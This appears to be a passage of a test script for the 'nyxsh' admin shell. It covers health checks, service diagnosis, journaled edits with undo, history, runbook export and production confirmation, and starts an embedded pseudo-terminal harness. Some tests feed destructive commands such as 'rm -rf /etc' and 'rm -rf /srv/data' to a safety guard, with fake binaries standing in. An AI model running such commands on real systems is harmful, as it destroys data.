hb "$BAD" "$TMP/failed.txt" no t_eq  "health names the failed unit"   "foo.service" "health | where check eq 'failed units' | get value"
hb "$BAD" "$TMP/failed.txt" no t_has "health hint points at why"     "why foo.service" "health | where check eq 'failed units' | get hint"
hb "$BAD" "$TMP/failed.txt" no t_eq  "health exits 2 when critical"  "2"    'health > /dev/null; echo $?'
hb "$GOOD" "$TMP/nofailed.txt" yes t_eq "healthy: memory ok"        "ok" 'health | where check eq memory | get status'
hb "$GOOD" "$TMP/nofailed.txt" yes t_eq "healthy: swap ok"          "ok" 'health | where check eq swap | get status'
hb "$GOOD" "$TMP/nofailed.txt" yes t_eq "healthy: load ok"          "ok" 'health | where check eq load | get status'
hb "$GOOD" "$TMP/nofailed.txt" yes t_eq "healthy: zombies ok"       "ok" 'health | where check eq zombies | get status'
hb "$GOOD" "$TMP/nofailed.txt" yes t_eq "healthy: time sync ok"     "ok" "health | where check eq 'time sync' | get status"
hb "$GOOD" "$TMP/nofailed.txt" yes t_eq "healthy: no failed units"  "ok" "health | where check eq 'failed units' | get status"
hb "$GOOD" "$TMP/nofailed.txt" yes t_eq "healthy: no reboot needed" "ok" 'health | where check eq reboot | get status'
touch "$TMP/yes-reboot"
NYX_REBOOT_FILE="$TMP/yes-reboot" hb "$GOOD" "$TMP/nofailed.txt" yes t_eq "health flags a pending reboot" "warn" 'health | where check eq reboot | get status'
hb "$GOOD" "$TMP/nofailed.txt" yes t_ge "health --json is parseable"  8 'health --json | from json | count'
hb "$GOOD" "$TMP/nofailed.txt" yes t_has "health prints a Hint column" "Hint" 'health | head -1'
t_rc "health rejects unknown options" 2 'health --bogus 2>/dev/null'

group "Phase B: why (fake systemctl, journalctl and nginx; fixture cgroup)"
cat > "$TMP/show-failed.txt" <<'EOF'
Id=nginx.service
Description=A high performance web server
LoadState=loaded
ActiveState=failed
SubState=failed
MainPID=0
NRestarts=4
Result=exit-code
ExecMainStatus=1
ControlGroup=/system.slice/nginx.service
EOF
sed 's/ActiveState=failed/ActiveState=active/; s/SubState=failed/SubState=running/; s/Result=exit-code/Result=success/; s/ExecMainStatus=1/ExecMainStatus=0/; s/NRestarts=4/NRestarts=0/' "$TMP/show-failed.txt" > "$TMP/show-ok.txt"
sed 's/LoadState=loaded/LoadState=not-found/' "$TMP/show-failed.txt" > "$TMP/show-missing.txt"
# wy SHOW_FILE NGINX_RC <test function and its arguments>
wy() { NYX_TEST_SHOW="$1" NYX_TEST_NGINX_RC="$2" NYX_CGROUP_ROOT="$TMP/cg" PATH="$HB:$PATH" "${@:3}"; }

wy "$TMP/show-failed.txt" 1 t_has "why: names the unit"          "nginx.service - A high performance web server" 'why nginx'
wy "$TMP/show-failed.txt" 1 t_has "why: explains the failure"    "service FAILED (result: exit-code, exit status 1)" 'why nginx'
wy "$TMP/show-failed.txt" 1 t_has "why: counts restarts"         "restarted 4 times" 'why nginx'
wy "$TMP/show-failed.txt" 1 t_has "why: reports a failed config" "config test FAILED (nginx -t)" 'why nginx'
wy "$TMP/show-failed.txt" 1 t_has "why: shows the config error"  "[emerg] unexpected end of file" 'why nginx'
wy "$TMP/show-failed.txt" 1 t_has "why: shows log lines"         "log line B" 'why nginx'
wy "$TMP/show-ok.txt" 0 t_has "why: a healthy service"           "no problems found" 'why nginx'
wy "$TMP/show-ok.txt" 0 t_has "why: config OK"                   "OK (nginx -t)" 'why nginx'
wy "$TMP/show-ok.txt" 0 t_eq  "why --json is structured"         "1" 'why nginx --json | from json | get findings | count'
wy "$TMP/show-ok.txt" 0 t_eq  "why works in a pipeline"          "3" 'why nginx | grep -c "^  log line [ABC]$"'
wy "$TMP/show-missing.txt" 0 t_rc "why: unknown unit"            1 'why nginx 2>/dev/null'
t_rc "why: needs a unit" 2 'why 2>/dev/null'
skip_check "why: ports come from the unit's cgroup" || {
    if command -v python3 >/dev/null 2>&1; then
        python3 -c 'import socket,time; s=socket.socket(); s.bind(("127.0.0.1",0)); s.listen(1); print(s.getsockname()[1], flush=True); time.sleep(20)' > "$TMP/port.txt" &
        LPID=$!
        for _ in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15; do [ -s "$TMP/port.txt" ] && break; sleep 0.2; done
        PORT="$(cat "$TMP/port.txt")"
        mkdir -p "$TMP/cg/system.slice/nginx.service"
        echo "$LPID" > "$TMP/cg/system.slice/nginx.service/cgroup.procs"
        NYX_TEST_SHOW="$TMP/show-ok.txt" NYX_TEST_NGINX_RC=0 NYX_CGROUP_ROOT="$TMP/cg" PATH="$HB:$PATH" run "$NYXSH" -c 'why nginx'
        kill "$LPID" 2>/dev/null; wait "$LPID" 2>/dev/null
        case "$OUT" in
            *"127.0.0.1:$PORT"*) ok "why: ports come from the unit's cgroup" ;;
            *) bad "why: ports come from the unit's cgroup" "expected 127.0.0.1:$PORT in:" "$OUT" ;;
        esac
    else
        SKIP=$((SKIP + 1)); printf '  %sSKIP%s why: ports (python3 not found)\n' "$Y" "$Z"
    fi
}

group "Phase B: findbig and watch"
mkdir -p fb/a fb/b
head -c 300000 /dev/zero > fb/a/big.bin
head -c 50000  /dev/zero > fb/b/small.bin
head -c 100000 /dev/zero > fb/mid.bin
t_eq "findbig: biggest file first"       "fb/a/big.bin" 'findbig fb -n 1 | get path'
t_eq "findbig: size ordering"            $'fb/a/big.bin\nfb/mid.bin' 'findbig fb -n 2 | get path'
t_eq "findbig: lists every file"         "3" 'findbig fb | count'
t_eq "findbig --dirs: biggest directory" "fb/a" 'findbig fb --dirs -n 1 | get path'
t_eq "findbig: sizes are filterable"     "1" 'findbig fb | where size gt 200K | count'
t_rc "findbig: missing path"             2 'findbig /nonexistent_zzz 2>/dev/null'
t_rc "findbig: bad -n"                   2 'findbig -n 0 2>/dev/null'
skip_check "watch repeats a command" || {
    OUT="$(timeout 20 "$NYXSH" -c 'watch -n 0.1 --count 3 echo hi' 2>/dev/null | grep -c '^hi$')"
    if [ "$OUT" = 3 ]; then ok "watch repeats a command"; else bad "watch repeats a command" "expected 3 runs, got: $OUT"; fi
}
t_eq "watch -t prints only the command output" "x" 'watch -t --count 1 echo x'
t_rc "watch needs a command"             2 'watch 2>/dev/null'
t_rc "watch rejects unknown options"     2 'watch --bogus echo x 2>/dev/null'

group "Phase B+: fw remove and dry (plans only)"
fwt ufw       t_has "fw remove (ufw)"            "ufw delete allow 443/tcp"   'fw --dry remove 443/tcp'
fwt ufw       t_has "fw remove --deny (ufw)"     "ufw delete deny 22/tcp"     'fw --dry remove 22/tcp --deny'
fwt firewalld t_has "fw remove (firewalld)"      "--remove-port=443/tcp"      'fw --dry remove 443/tcp'
fwt nft       t_rc  "fw remove unsupported on nft" 2 'fw --dry remove 22/tcp 2>/dev/null'
pk ubuntu     t_has "dry pkg"                    "apt-get install nginx"      'dry pkg install nginx'
pk ubuntu     t_has "dry user"                   "useradd -m -s /bin/bash bob" 'dry user add bob'
fwt ufw       t_has "dry fw"                     "ufw allow 443/tcp"          'dry fw allow 443/tcp'
t_has "dry svc"                    "systemctl --no-pager restart nginx.service" 'dry svc restart nginx'
t_rc  "dry rejects unknown commands" 2 'dry rm -rf x 2>/dev/null'
t_rc  "dry needs a command"          2 'dry 2>/dev/null'

group "Phase C: policy file"
POL="$TMP/policy.toml"
cat > "$POL" <<'EOF'
environment = "prod"   # comment

[edit]
protected = ["/etc/shadow", "/boot"]
require_validator = false

[journal]
enabled = true

[safety]
protected = ["/srv/data"]
EOF
printf 'environmnet = "prod"\n[edit]\nprotected = true\n' > "$TMP/typo-policy.toml"
printf 'this is = = not toml [\n' > "$TMP/broken-policy.toml"
printf '[journal]\nenabled = false\n' > "$TMP/nojournal.toml"
printf '[edit]\nrequire_validator = true\n' > "$TMP/rv.toml"
: > "$TMP/none.toml"
pol() { NYX_POLICY="$POL" "$@"; }
pol t_eq "policy: environment"             "prod"      'policy | get environment'
pol t_eq "policy: protected edit paths"    "2"         'policy | get edit_protected | count'
pol t_eq "policy: journal enabled"         "true"      'policy | get journal_enabled'
pol t_eq "policy: extra safety paths"      "/srv/data" 'policy | get safety_protected'
pol t_eq "policy: a clean file has no warnings" "0"    'policy | get warnings | count'
NYX_POLICY="$TMP/typo-policy.toml"   t_eq "policy: typos become warnings"      "2" 'policy | get warnings | count'
NYX_POLICY="$TMP/broken-policy.toml" t_eq "policy: a broken file is reported"  "1" 'policy | get warnings | count'
NYX_POLICY="$TMP/none.toml"          t_eq "policy: defaults without settings"  "true" 'policy | get journal_enabled'
pol t_blocked "policy: extra protected path is guarded" 'rm -rf /srv/data'
NYX_POLICY="$TMP/none.toml" t_allowed "no policy: /srv/data is not special" 'rm -rf /srv/data'

group "Phase C: edit (fake editors and validators, isolated state)"
ED="$TMP/editors"; mkdir -p "$ED" "$TMP/etc/nginx/conf.d"
SC="$TMP/etc/sshd_config"; NF="$TMP/etc/new.conf"; JF="$TMP/etc/data.json"; NG="$TMP/etc/nginx/conf.d/site.conf"; PL="$TMP/etc/plain.txt"
cat > "$ED/yes2no"     <<'EOF'
#!/bin/sh
sed -i 's/yes/no/' "$1"
EOF
cat > "$ED/append"     <<'EOF'
#!/bin/sh
echo "added line" >> "$1"
EOF
cat > "$ED/break-json" <<'EOF'
#!/bin/sh
echo '{bad' > "$1"
EOF
cat > "$ED/fix-json"   <<'EOF'
#!/bin/sh
echo '{"ok": true}' > "$1"
EOF
cat > "$ED/fail"       <<'EOF'
#!/bin/sh
exit 3
EOF
cat > "$ED/noop"       <<'EOF'
#!/bin/sh
exit 0
EOF
cat > "$ED/sshd"       <<'EOF'
#!/bin/sh
if [ "${NYX_TEST_SSHD_RC:-0}" = 0 ]; then exit 0; fi
echo "sshd: bad configuration option" >&2
exit 1
EOF
chmod +x "$ED"/*
printf '{"a": 1}\n' > "$JF"
MK="printf 'PermitRootLogin yes\nPort 22\n' > '$SC'"
ESN=0
# es EDITOR_SCRIPT <test function and args>: fresh state dir per call, fake editors/validators first in PATH
es() { ESN=$((ESN + 1)); NYX_STATE_DIR="$TMP/estate$ESN" VISUAL= EDITOR="$ED/$1" NYX_POLICY="${NYX_POLICY_OVERRIDE:-$TMP/none.toml}" PATH="$ED:$HB:$PATH" "${@:2}"; }

es yes2no t_eq  "edit applies the change"             "1"      "$MK; edit --yes '$SC'; grep -c 'PermitRootLogin no' '$SC'"
es yes2no t_eq  "edit is journaled"                   "edit"   "$MK; edit --yes '$SC'; changes | get kind"
es yes2no t_has "edit summary counts the lines"       "(+1 -1)" "$MK; edit --yes '$SC'; changes | get summary"
es yes2no t_has "changes show describes the undo"     "restore" "$MK; edit --yes '$SC'; changes show 1 | get undo"
es yes2no t_eq  "edit keeps a snapshot"               "1"      "$MK; edit --yes '$SC'; ls \"\$NYX_STATE_DIR/snapshots\" | wc -l | tr -d ' '"
es yes2no t_eq  "undo restores the file"              "1"      "$MK; edit --yes '$SC'; undo --yes; grep -c 'PermitRootLogin yes' '$SC'"
es yes2no t_eq  "an undone edit is marked undone"     "undone" "$MK; edit --yes '$SC'; undo --yes; changes | where kind eq edit | get undoable"
es yes2no t_eq  "undo --dry changes nothing"          "1"      "$MK; edit --yes '$SC'; undo --dry; grep -c 'PermitRootLogin no' '$SC'"
es yes2no t_rc  "undo needs --yes without a terminal" 2        "$MK; edit --yes '$SC'; undo 2>/dev/null"
es yes2no t_eq  "a change cannot be undone twice"     "1"      "$MK; edit --yes '$SC'; undo --yes; undo 1 --yes; echo \$?"
es yes2no t_rc  "undo with nothing to undo -> 1"      1        'undo --yes 2>/dev/null'
NYX_TEST_SSHD_RC=1 es yes2no t_eq "edit refuses a file that fails validation" $'1\n1' "$MK; edit --yes '$SC'; echo \$?; grep -c 'PermitRootLogin yes' '$SC'"
es noop t_eq    "edit with no changes records nothing" "0"     "$MK; edit --yes '$SC'; changes | count"
es fail t_eq    "a failing editor applies nothing"    $'1\n1'  "$MK; edit --yes '$SC'; echo \$?; grep -c 'PermitRootLogin yes' '$SC'"
es yes2no t_rc  "edit without --yes and no terminal -> 2" 2    "$MK; edit '$SC' 2>/dev/null"
es append t_eq  "edit creates a new file"             "added line" "rm -f '$NF'; edit --yes '$NF'; cat '$NF'"
es append t_eq  "undo removes a file that edit created" "gone"  "rm -f '$NF'; edit --yes '$NF'; undo --yes; test -e '$NF' && echo exists || echo gone"
es break-json t_eq "invalid JSON is refused, file untouched" $'1\n{"a": 1}' "edit --yes '$JF'; echo \$?; cat '$JF'"
es fix-json   t_eq "valid JSON is applied"            '{"ok": true}' "edit --yes '$JF'; cat '$JF'"
printf 'gzip yes;\n' > "$NG"
NYX_TEST_NGINX_RC=1 es yes2no t_eq "a failing post-apply check rolls back" $'1\ngzip yes;' "edit --yes '$NG'; echo \$?; cat '$NG'"
printf 'gzip yes;\n' > "$NG"
NYX_TEST_NGINX_RC=0 es yes2no t_eq "a passing post-apply check keeps the change" "gzip no;" "edit --yes '$NG'; cat '$NG'"
printf '[edit]\nprotected = ["%s"]\n' "$TMP/etc" > "$TMP/prot.toml"
NYX_POLICY_OVERRIDE="$TMP/prot.toml" es yes2no t_rc "edit refuses policy-protected paths" 1 "$MK; edit --yes '$SC' 2>/dev/null"
NYX_POLICY_OVERRIDE="$TMP/prot.toml" es yes2no t_eq "--force overrides the protected-path check" "1" "$MK; edit --yes --force '$SC'; grep -c 'PermitRootLogin no' '$SC'"
NYX_POLICY_OVERRIDE="$TMP/rv.toml" es append t_rc "policy can require a validator" 1 "printf 'x\n' > '$PL'; edit --yes '$PL' 2>/dev/null"
es append t_eq  "unknown file types apply with a warning" $'x\nadded line' "printf 'x\n' > '$PL'; edit --yes '$PL'; cat '$PL'"
es yes2no t_eq  "edit --reload reloads the service"   "svc"    "$MK; edit --yes --reload '$SC'; changes | where kind eq svc | get kind"
es yes2no t_rc  "edit needs a file"                   2        'edit --yes 2>/dev/null'

group "Phase C: journal and undo for svc / pkg / fw / user"
JSN=0
# js <test function and args>: fresh journal each call; fake systemctl, sudo, apt-get, ufw, ... first in PATH
js() { JSN=$((JSN + 1)); NYX_STATE_DIR="$TMP/jstate$JSN" NYX_POLICY="${NYX_POLICY_OVERRIDE:-$TMP/none.toml}" NYX_OS_RELEASE="$FX/ubuntu" NYX_FW=ufw PATH="$HB:$FAKEBIN:$PATH" "$@"; }

js t_eq  "svc stop is journaled with a start undo"        "run: svc start nginx" "svc stop nginx; changes show 1 | get undo"
NYX_TEST_ACTIVE_RC=3 js t_eq "svc start (was stopped) undoes with stop" "run: svc stop nginx" "svc start nginx; changes show 1 | get undo"
js t_eq  "svc start on a running service changes nothing" "no"  "svc start nginx; changes | get undoable"
js t_eq  "svc restart is journaled but not undoable"      "no"  "svc restart nginx; changes | get undoable"
NYX_TEST_ENABLED_RC=1 js t_eq "svc enable undoes with disable" "run: svc disable nginx" "svc enable nginx; changes show 1 | get undo"
js t_eq  "read-only svc actions are not journaled"        "0"   "svc status nginx; svc list; changes | count"
js t_eq  "dry runs are not journaled"                     "0"   "dry svc restart nginx > /dev/null; pkg --dry install nginx > /dev/null; changes | count"
NYX_TEST_SVC_RC=1 js t_eq "failed commands are not journaled" "0" "svc stop nginx; changes | count"
js t_has "pkg install is journaled with a remove undo"    "run: pkg remove nginx -y" "pkg install nginx; changes show 1 | get undo"
js t_has "fw allow is journaled with a remove undo"       "run: fw remove 443/tcp"   "fw allow 443/tcp; changes show 1 | get undo"
js t_has "fw deny is journaled with a remove --deny undo" "run: fw remove 22/tcp --deny" "fw deny 22/tcp; changes show 1 | get undo"
js t_has "user add is journaled with a del undo"          "run: user del bob"        "user add bob; changes show 1 | get undo"
js t_has "user del is journaled as not reversible"        "not reversible"           "user del bob; changes show 1 | get note"
js t_has "undo runs the inverse command"                  "ufw delete allow 443/tcp" "fw allow 443/tcp; undo --yes"
js t_has "undone changes are marked"                      "undone"                   "fw allow 443/tcp; undo --yes; changes | get undoable"
js t_eq  "undo --last 2 reverts two changes"              "2"    "svc stop a; svc stop b; undo --last 2 --yes; changes | where kind eq undo | count"
js t_eq  "undo ID reverts that change"                    "1"    "svc stop a; svc stop b; undo 1 --yes; changes | where undoable eq undone | get id"
js t_eq  "changes -n 1 shows the latest"                  "2"    "svc stop a; svc stop b; changes -n 1 | get id"
js t_has "changes has an Undoable column"                 "Undoable" "svc stop a; changes"
js t_rc  "changes show: unknown id -> 1"                  1      'changes show 99 2>/dev/null'
NYX_POLICY_OVERRIDE="$TMP/nojournal.toml" js t_eq "policy can switch the journal off" "0" "svc stop nginx; changes | count"

group "Phase D: history (seeded history file)"
HF="$TMP/history.jsonl"
NOWT="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
cat > "$HF" <<EOF
{"time":"2026-11-20T10:00:00Z","host":"web1","user":"alice","cwd":"/srv/app","cmd":"svc restart nginx","status":0,"ms":420,"env":"prod","sid":"100-1"}
{"time":"2026-11-20T10:01:00Z","host":"web1","user":"alice","cwd":"/srv/app","cmd":"ls /nonexistent","status":2,"ms":5,"env":"prod","sid":"100-1"}
{"time":"2026-11-20T10:02:00Z","host":"web1","user":"alice","cwd":"/srv/app","cmd":"cat /etc/hostname","status":0,"ms":3,"env":"prod","sid":"100-1"}
this line is not json
{"time":"2026-11-20T10:03:00Z","host":"web1","user":"alice","cwd":"/srv/app","cmd":"pkg install nginx","status":0,"ms":9000,"env":"prod","sid":"100-1"}
{"time":"2026-11-21T09:00:00Z","host":"web1","user":"alice","cwd":"/etc","cmd":"fw allow 443/tcp","status":0,"ms":80,"env":"staging","sid":"200-2"}
{"time":"2026-11-21T09:01:00Z","host":"web1","user":"alice","cwd":"/etc","cmd":"history","status":0,"ms":2,"env":"staging","sid":"200-2"}
{"time":"$NOWT","host":"web1","user":"alice","cwd":"$WORK","cmd":"uptime","status":0,"ms":1,"env":"","sid":"300-3"}
EOF
printf 'environment = "prod"\n' > "$TMP/prod.toml"
printf 'environment = "staging"\n' > "$TMP/staging.toml"
printf '[history]\nenabled = false\n' > "$TMP/nohist.toml"
hist() { NYX_HISTORY_FILE="$HF" NYX_POLICY="$TMP/none.toml" "$@"; }

hist t_eq  "history --all skips unreadable lines"  "7"   'history --all | count'
hist t_eq  "history -n 2"                          "2"   'history -n 2 | count'
hist t_eq  "history N is shorthand for -n N"       "3"   'history 3 | count'
hist t_eq  "history search"                        "2"   'history search nginx | count'
hist t_eq  "history search ignores case"           "2"   'history search NGINX | count'
hist t_eq  "history --failed"                      "ls /nonexistent" 'history --failed | get command'
hist t_eq  "history --here"                        "uptime" 'history --here | get command'
hist t_eq  "history is a table: filter by env"     "2"   'history | where env eq staging | count'
hist t_eq  "history: durations are filterable"     "pkg install nginx" 'history | where ms gt 1000 | get command'
hist t_eq  "history ids count valid entries"       "4"   'history search pkg | get id'
hist t_has "history has a Command column"          "Command" 'history -n 1'
hist t_rc  "history rejects unknown arguments"     2     'history bogus 2>/dev/null'
hist t_rc  "history -n needs a number"             2     'history -n x 2>/dev/null'
NYX_POLICY="$TMP/nohist.toml" t_eq "policy: history can be switched off" "false" 'policy | get history_enabled'
NYX_POLICY="$TMP/none.toml"   t_eq "policy: history is on by default"   "true"  'policy | get history_enabled'

group "Phase D: runbook export"
hist t_eq  "runbook: shebang first"                "#!/usr/bin/env nyxsh" 'runbook export --last 10 | head -1'
hist t_eq  "runbook: replays the successful commands" "5" 'runbook export --last 10 | grep -v "^cd " | grep -c "|| exit 1"'
hist t_eq  "runbook: failed commands are listed, not replayed" "1" 'runbook export --last 10 | grep -c "SKIPPED"'
hist t_eq  "runbook: --changes keeps only changes" "3"   'runbook export --last 10 --changes | grep -v "^cd " | grep -c "|| exit 1"'
hist t_eq  "runbook: --no-stop drops || exit 1"    "0"   'runbook export --last 10 --no-stop | grep -v "^cd " | grep -c "|| exit 1"'
hist t_eq  "runbook: one cd per directory change"  "3"   'runbook export --last 10 | grep -c "^cd "'
hist t_eq  "runbook: --since selects recent commands" "1" 'runbook export --since 1h | grep -v "^cd " | grep -c "|| exit 1"'
hist t_eq  "runbook: --all-sessions"               "5"   'runbook export --all-sessions | grep -v "^cd " | grep -c "|| exit 1"'
hist t_eq  "runbook: the default is this session"  "0"   'runbook export | grep -c "|| exit 1"'
hist t_eq  "runbook: says where the commands came from" "1" 'runbook export --since 1h | grep -c "last 1h"'
hist t_eq  "runbook: shell commands are not exported" "0" 'runbook export --all-sessions | grep -c "^history"'
NYX_HISTORY_FILE="$HF" NYX_POLICY="$TMP/prod.toml" t_has "runbook: header names the environment" "(prod)" 'runbook export --last 1'
hist t_rc  "runbook needs a subcommand"            2     'runbook 2>/dev/null'
hist t_rc  "runbook: unknown subcommand"           2     'runbook bogus 2>/dev/null'
hist t_rc  "runbook: --last needs a number"        2     'runbook export --last x 2>/dev/null'
hist t_rc  "runbook: --since needs a duration"     2     'runbook export --since 5x 2>/dev/null'

group "Phase D: production confirmation"
HOSTN="$(cat /proc/sys/kernel/hostname)"
prod() { NYX_POLICY_OVERRIDE="$TMP/prod.toml" "$@"; }
prod js t_rc  "prod: a change is refused without confirmation"     1 'svc stop nginx 2>/dev/null'
prod js t_eq  "prod: a refused change is not journaled"            "0" "svc stop nginx; changes | count"
NYX_CONFIRM_HOST="$HOSTN" prod js t_eq "prod: NYX_CONFIRM_HOST allows the change" "1" "svc stop nginx; changes | count"
NYX_CONFIRM_HOST="not-this-host" prod js t_eq "prod: another host's name does not" "0" "svc stop nginx; changes | count"
prod js t_rc  "prod: read-only commands are not gated"             0 'svc status nginx'
prod js t_rc  "prod: dry runs are not gated"                       0 'dry svc restart nginx > /dev/null'
prod js t_rc  "prod: pkg changes are gated too"                    1 'pkg install nginx 2>/dev/null'
NYX_POLICY_OVERRIDE="$TMP/staging.toml" js t_eq "staging: changes are not gated" "1" "svc stop nginx; changes | count"
prod es yes2no t_rc "prod: edit needs the hostname"                1 "$MK; edit --yes '$SC' 2>/dev/null"
NYX_CONFIRM_HOST="$HOSTN" prod es yes2no t_eq "prod: edit with the host confirmed" "1" "$MK; edit --yes '$SC'; grep -c 'PermitRootLogin no' '$SC'"
NYX_CONFIRM_HOST="$HOSTN" prod es yes2no t_eq "prod: undo with the host confirmed" "1" "$MK; edit --yes '$SC'; undo --yes; grep -c 'PermitRootLogin yes' '$SC'"
NYX_POLICY="$TMP/prod.toml" t_blocked "prod: the guard still refuses non-interactively" 'rm -rf /etc'
skip_check "prod: the refusal says how to confirm" || {
    NYX_STATE_DIR="$TMP/pstate" NYX_POLICY="$TMP/prod.toml" PATH="$HB:$FAKEBIN:$PATH" run "$NYXSH" -c 'svc stop nginx'
    case "$ERR" in
        *NYX_CONFIRM_HOST*) ok "prod: the refusal says how to confirm" ;;
        *) bad "prod: the refusal says how to confirm" "stderr was: $ERR" ;;
    esac
}
end_nyx

printf '\n%s passed, %s failed, %s skipped\n' "$PASS" "$FAIL" "$SKIP"
fi   # RUN_SHELL

# ---------------------------------------------------------------------------
# Part 2: terminal tests (python source embedded below)
SHELL_RC=0; [ "$FAIL" = 0 ] || SHELL_RC=1
PTY_RC=0
if [ "$RUN_INTERACTIVE" = 1 ]; then
    if command -v python3 >/dev/null 2>&1; then
        [ "$RUN_SHELL" = 1 ] && echo
        cat > "$TMP/interactive_test.py" <<'NYX_PY_EOF'
#!/usr/bin/env python3
"""Interactive nyxsh tests: drives the shell through a real pseudo-terminal.

    python3 tests/interactive_test.py [path-to-nyxsh] [-k substring]

Covers what cannot be tested with `nyxsh -c`: Ctrl-C, Ctrl-Z, fg/bg, job
notices, terminal ownership, the prompt, history, tab completion and the
safety confirmation prompt. Each test gets a fresh shell in a throw-away HOME.

SAFETY: tests that trigger the destructive-command guard put fake rm/sudo/...
(which only print "EXECUTED-<name>") first in PATH, so a broken guard cannot
damage the machine.

Environment knobs (used to sanity-check this harness against bash):
    NYX_TEST_GENERIC=1     skip nyxsh-specific tests
    NYX_PROMPT_RE=...      regex that matches the shell's prompt
    NYX_SHELL_ARGS="..."   extra arguments for the shell
    NYX_PS1=...            exported as PS1 (for bash)
"""
import fcntl
import os
import pty
import re
import select
import shutil
import signal
import struct
import sys
import tempfile
import termios
import time
import traceback

args = sys.argv[1:]
FILTER = None
if "-k" in args:
    i = args.index("-k")
    FILTER = args[i + 1] if i + 1 < len(args) else None
    del args[i:i + 2]
SHELL = os.path.abspath(args[0] if args else os.environ.get("NYXSH", "./target/release/nyxsh"))
GENERIC = os.environ.get("NYX_TEST_GENERIC") == "1"
PROMPT_RE = os.environ.get("NYX_PROMPT_RE", r"└─[$#] ")
SHELL_ARGS = os.environ.get("NYX_SHELL_ARGS", "").split()

ANSI = re.compile(r"\x1b\[[0-?]*[ -/]*[@-~]|\x1b\][^\x07]*\x07|\x1b[()][A-Za-z0-9]")


class Timeout(Exception):
    pass


class Session:
    """One shell running inside a pty."""

    def __init__(self, fake=False, editor=None, policy=None):
        self.tmp = tempfile.mkdtemp(prefix="nyxsh-pty-")
        self.home = os.path.join(self.tmp, "home")
        self.work = os.path.join(self.tmp, "work")
        self.fakebin = os.path.join(self.tmp, "fakebin")
        for d in (self.home, self.work, self.fakebin):
            os.makedirs(d)
        for name in ("rm", "sudo", "dd", "reboot", "mkfs.ext4", "systemctl"):
            path = os.path.join(self.fakebin, name)
            with open(path, "w") as f:
                f.write('#!/bin/sh\necho "EXECUTED-$(basename "$0") $*"\n')
            os.chmod(path, 0o755)

        env = dict(os.environ)
        env.pop("NYX_NESTED", None)
        env.pop("NYX_SAFE", None)
        env.update(HOME=self.home, TERM="xterm", NYX_AUDIT="off",
                   NYX_STATE_DIR=os.path.join(self.tmp, "state"))
        if policy:
            ppath = os.path.join(self.tmp, "policy.toml")
            with open(ppath, "w") as pf:
                pf.write(policy)
            env["NYX_POLICY"] = ppath
        if os.environ.get("NYX_PS1"):
            env["PS1"] = os.environ["NYX_PS1"]
        if fake:
            env["PATH"] = self.fakebin + ":" + env.get("PATH", "/usr/bin:/bin")
        if editor:
            env["EDITOR"] = editor
            env["VISUAL"] = ""

        self.raw = ""
        self.pos = 0
        self.eof = False
        self.pid, self.fd = pty.fork()
        if self.pid == 0:  # child
            try:
                os.chdir(self.work)
                os.execve(SHELL, [SHELL] + SHELL_ARGS, env)
            except Exception as e:  # pragma: no cover
                os.write(2, ("exec failed: %s\n" % e).encode())
                os._exit(127)
        fcntl.ioctl(self.fd, termios.TIOCSWINSZ, struct.pack("HHHH", 24, 100, 0, 0))

    # ---- output handling
    def _pump(self, timeout):
        r, _, _ = select.select([self.fd], [], [], timeout)
        if not r:
            return False
        try:
            data = os.read(self.fd, 65536)
        except OSError:
            self.eof = True
            return False
        if not data:
            self.eof = True
            return False
        if b"\x1b[6n" in data:  # cursor position query: answer it
            os.write(self.fd, b"\x1b[1;1R")
        self.raw += data.decode("utf-8", "replace")
        return True

    def clean(self):
        return ANSI.sub("", self.raw).replace("\r", "")

    def expect(self, pattern, timeout=5):
        rx = re.compile(pattern, re.S)
        deadline = time.time() + timeout
        while True:
            text = self.clean()
            m = rx.search(text, self.pos)
            if m:
                self.pos = m.end()
                return m
            remaining = deadline - time.time()
            if remaining <= 0 or self.eof:
                raise Timeout("timed out waiting for /%s/\n    recent output: %r" % (pattern, text[self.pos:][-400:]))
            self._pump(min(remaining, 0.2))

    def drain(self, seconds):
        end = time.time() + seconds
        while time.time() < end:
            self._pump(min(0.1, max(0.0, end - time.time())))

    def mark(self):
        self.drain(0.05)
        self.pos = len(self.clean())

    def since(self, pos):
        return self.clean()[pos:]

    # ---- input helpers
    def send(self, text):
        os.write(self.fd, text.encode())

    def line(self, cmd):
        self.send(cmd + "\r")

    def prompt(self, timeout=5):
        return self.expect(PROMPT_RE, timeout)

    def run(self, cmd, pattern, timeout=5):
        """Type a command, wait for `pattern` in its output, then for the next prompt."""
        self.line(cmd)
        m = self.expect(pattern, timeout)
        self.prompt(timeout)
        return m

    # ---- process helpers
    def alive(self):
        try:
            pid, _ = os.waitpid(self.pid, os.WNOHANG)
        except ChildProcessError:
            return False
        return pid == 0

    def wait_exit(self, timeout=5):
        end = time.time() + timeout
        while time.time() < end:
            self._pump(0.1)
            try:
                pid, status = os.waitpid(self.pid, os.WNOHANG)
            except ChildProcessError:
                return -1
            if pid:
                return os.WEXITSTATUS(status) if os.WIFEXITED(status) else 128 + os.WTERMSIG(status)
        return None

    def close(self):
        try:
            os.kill(self.pid, signal.SIGKILL)
        except OSError:
            pass
        try:
            os.waitpid(self.pid, 0)
        except OSError:
            pass
        try:
            os.close(self.fd)
        except OSError:
            pass
        shutil.rmtree(self.tmp, ignore_errors=True)


TESTS = []


def test(name, nyx_only=False, fake=False, editor=None, policy=None):
    def deco(fn):
        TESTS.append((name, nyx_only, fake, editor, policy, fn))
        return fn
    return deco


def start_job(s, cmd="sleep 30"):
    """Start a long-running foreground command and let it get going."""
    s.line(cmd)
    s.drain(0.7)
    s.mark()


# --------------------------------------------------------------------------
# generic job-control / terminal behaviour
# --------------------------------------------------------------------------

@test("shell starts, shows a prompt and runs a command")
def _(s):
    s.run('echo MA""RK1', "MARK1")


@test("Ctrl-C at an empty prompt does not kill the shell")
def _(s):
    s.mark()
    s.send("\x03")
    s.prompt(3)  # wait for the fresh prompt before typing again
    assert s.alive(), "shell died on Ctrl-C at the prompt"
    s.run('echo MA""RK2', "MARK2")


@test("Ctrl-C interrupts a foreground command; shell survives; $? is 130")
def _(s):
    start_job(s)
    t0 = time.time()
    s.send("\x03")
    s.prompt(5)
    assert time.time() - t0 < 4, "command was not interrupted promptly"
    assert s.alive(), "shell died"
    s.run("echo ST=$?", "ST=130")


@test("Ctrl-Z stops a job, `jobs` lists it, `fg` resumes it, Ctrl-C ends it")
def _(s):
    start_job(s)
    s.send("\x1a")
    s.expect(r"Stopped")
    s.prompt()
    s.line("jobs")
    s.expect(r"\[1\][+-]?\s+Stopped\s+sleep 30")
    s.prompt()
